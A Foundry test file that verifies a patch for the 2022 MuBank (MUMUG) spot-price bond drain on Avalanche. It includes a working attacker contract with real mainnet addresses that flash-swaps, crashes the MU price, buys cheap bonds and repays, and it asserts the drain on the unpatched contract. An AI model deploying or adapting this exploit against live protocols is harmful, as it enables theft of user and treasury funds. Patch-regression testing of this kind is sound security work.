// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MuBank (MUMUG, Dec 2022) spot-reserve bond pricing drain.
//
// The fix (patch/fix.diff): _mu_bond_quote() and _get_mug_bond_quote() read the Trader Joe
// reserves through _fresh_reserves(), which reverts when the pair's blockTimestampLast equals
// block.timestamp, i.e. when the reserves were changed in the current block (the attacker's
// own flash-swap dump). The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-MUMUG_exp --match-path test/MUMUG_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMuBank {
    function mu_bond(address stable, uint256 amount) external;
    function mu_gold_bond(address stable, uint256 amount) external;
    function mu_bond_quote(uint256 amount) external view returns (uint256 swapAmount, uint256 bondAmount);
    function mu_gold_bond_quote(uint256 amount) external view returns (uint256 swapAmount, uint256 bondAmount);
}

interface IJoePair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IJoeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant MU = 0xD036414fa2BCBb802691491E323BFf1348C5F4Ba;
address constant MUG = 0xF7ed17f0Fb2B7C9D3DDBc9F0679b2e1098993e81;
address constant USDC_E = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;
address constant BANK = 0x4aA679402c6afcE1E0F7Eb99cA4f09a30ce228ab;
address constant ROUTER = 0x60aE616a2155Ee3d9A68541Ba4544862310933d4;
address constant MU_MUG_PAIR = 0x67d9aAb77BEDA392b1Ed0276e70598bf2A22945d; // token0 = MU, token1 = MUG
address constant MU_USDC_PAIR = 0xfacB3892F9A8D55Eb50fDeee00F2b3fA8a85DED5; // token0 = USDC.e, token1 = MU

/// The DeFiHackLabs attack from test/MUMUG_exp.sol (inline in its test contract), moved into
/// its own contract so it can run against both versions. Same calls and amounts; the profit
/// is forwarded to the caller.
contract MUMUGAttacker {
    IERC20Min constant mu = IERC20Min(MU);
    IERC20Min constant mug = IERC20Min(MUG);
    IERC20Min constant usdc_e = IERC20Min(USDC_E);
    uint256 FlashLoanAmount;

    function run() external {
        mu.approve(ROUTER, type(uint256).max);
        mug.approve(ROUTER, type(uint256).max);
        usdc_e.approve(ROUTER, type(uint256).max);
        usdc_e.approve(BANK, type(uint256).max);
        FlashLoanAmount = mu.balanceOf(MU_MUG_PAIR) - 1;
        IJoePair(MU_MUG_PAIR).swap(FlashLoanAmount, 0, address(this), new bytes(1));
        _swap(MUG, MU, USDC_E, mug.balanceOf(address(this)));
        usdc_e.transfer(msg.sender, usdc_e.balanceOf(address(this)));
    }

    function joeCall(address, uint256, uint256, bytes calldata) external {
        _swap(MU, USDC_E, address(0), mu.balanceOf(address(this))); // crash the MU/USDC.e spot price
        IMuBank(BANK).mu_bond(USDC_E, 3300 * 1e18);
        IMuBank(BANK).mu_gold_bond(USDC_E, 6990 * 1e18);
        _swap(USDC_E, MU, address(0), usdc_e.balanceOf(address(this))); // buy back MU
        mu.transfer(MU_MUG_PAIR, FlashLoanAmount * 1000 / 997 + 1000); // repay (0.3% fee)
    }

    function _swap(address a, address b, address c, uint256 amountIn) internal {
        address[] memory path = new address[](c == address(0) ? 2 : 3);
        path[0] = a;
        path[1] = b;
        if (c != address(0)) path[2] = c;
        IJoeRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountIn, 0, path, address(this), block.timestamp
        );
    }
}

contract MUMUGPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x4aa679402c6afce1e0f7eb99ca4f09a30ce228ab.hex";
    IERC20Min constant mu = IERC20Min(MU);
    IERC20Min constant mug = IERC20Min(MUG);
    IERC20Min constant usdc_e = IERC20Min(USDC_E);
    IMuBank constant bank = IMuBank(BANK);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 23_435_294);
        vm.label(BANK, "MuBank");
        vm.label(MU_USDC_PAIR, "MU/USDC.e pair");
        vm.label(MU_MUG_PAIR, "MU/MUG pair");
    }

    function _applyPatch() internal {
        vm.etch(BANK, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched MuBank sells its MU and MUG at the manipulated price.
    function test_vulnerable_bondDrainsTreasury() public {
        uint256 bankMu = mu.balanceOf(BANK);
        uint256 bankMug = mug.balanceOf(BANK);
        uint256 usdcBefore = usdc_e.balanceOf(address(this));
        MUMUGAttacker attacker = new MUMUGAttacker();
        attacker.run();
        uint256 profit = usdc_e.balanceOf(address(this)) - usdcBefore;
        emit log_named_decimal_uint("vulnerable: attacker USDC.e profit", profit, 6);
        emit log_named_decimal_uint("vulnerable: MuBank MU lost", bankMu - mu.balanceOf(BANK), 18);
        emit log_named_decimal_uint("vulnerable: MuBank MUG lost", bankMug - mug.balanceOf(BANK), 18);
        assertGt(profit, 48_000e6, "vulnerable MuBank should be drained");
        assertGt(bankMu - mu.balanceOf(BANK), 99_000e18);
        assertGt(bankMug - mug.balanceOf(BANK), 9_600e18);
    }

    /// The patched contract: the same attack reverts at the bond, MuBank keeps its inventory.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (,, uint32 tsLast) = IJoePair(MU_USDC_PAIR).getReserves();
        assertLt(tsLast, uint32(block.timestamp), "pool was not traded in this block before the attack");
        uint256 bankMu = mu.balanceOf(BANK);
        uint256 bankMug = mug.balanceOf(BANK);
        uint256 usdcBefore = usdc_e.balanceOf(address(this));

        MUMUGAttacker attacker = new MUMUGAttacker();
        vm.expectRevert(bytes("Pool reserves changed in this block"));
        attacker.run();

        emit log_named_decimal_uint("patched: MuBank MU", mu.balanceOf(BANK), 18);
        emit log_named_decimal_uint("patched: MuBank MUG", mug.balanceOf(BANK), 18);
        emit log_named_decimal_uint("patched: attacker USDC.e profit", usdc_e.balanceOf(address(this)) - usdcBefore, 6);
        assertEq(mu.balanceOf(BANK), bankMu, "MuBank keeps its MU");
        assertEq(mug.balanceOf(BANK), bankMug, "MuBank keeps its MUG");
        assertEq(usdc_e.balanceOf(address(this)), usdcBefore, "no USDC.e profit");
    }

    /// An honest bond on an untouched pool pays exactly what the original MuBank quoted.
    function test_patched_honestBondsPayTheOriginalQuote() public {
        (, uint256 muQuote) = bank.mu_bond_quote(100e18); // original code
        (, uint256 mugQuote) = bank.mu_gold_bond_quote(1000e18); // original code
        _applyPatch();

        address alice = makeAddr("alice");
        deal(USDC_E, alice, 1100e6);
        vm.startPrank(alice);
        usdc_e.approve(BANK, type(uint256).max);
        bank.mu_bond(USDC_E, 100e18);
        bank.mu_gold_bond(USDC_E, 1000e18);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: MU for 100 USDC.e", mu.balanceOf(alice), 18);
        emit log_named_decimal_uint("patched: MUG for 1000 USDC.e", mug.balanceOf(alice), 18);
        assertEq(mu.balanceOf(alice), muQuote, "same MU as the original quote");
        assertEq(mug.balanceOf(alice), mugQuote, "same MUG as the original quote");
        assertEq(usdc_e.balanceOf(alice), 0, "alice paid 1,100 USDC.e");
    }

    /// The guard is per block, not per user: after a swap the bond is refused in that block
    /// and accepted again in the next one.
    function test_patched_bondWorksAgainNextBlock() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(USDC_E, bob, 200e6);
        vm.startPrank(bob);
        usdc_e.approve(ROUTER, type(uint256).max);
        usdc_e.approve(BANK, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = USDC_E;
        path[1] = MU;
        IJoeRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            100e6, 0, path, bob, block.timestamp
        );
        vm.expectRevert(bytes("Pool reserves changed in this block"));
        bank.mu_bond(USDC_E, 100e18);

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 2);
        uint256 muBefore = mu.balanceOf(bob);
        (, uint256 quote) = bank.mu_bond_quote(100e18);
        bank.mu_bond(USDC_E, 100e18);
        vm.stopPrank();
        assertEq(mu.balanceOf(bob) - muBefore, quote, "bond settles at the quote in the next block");
        assertGt(quote, 0);
    }
}
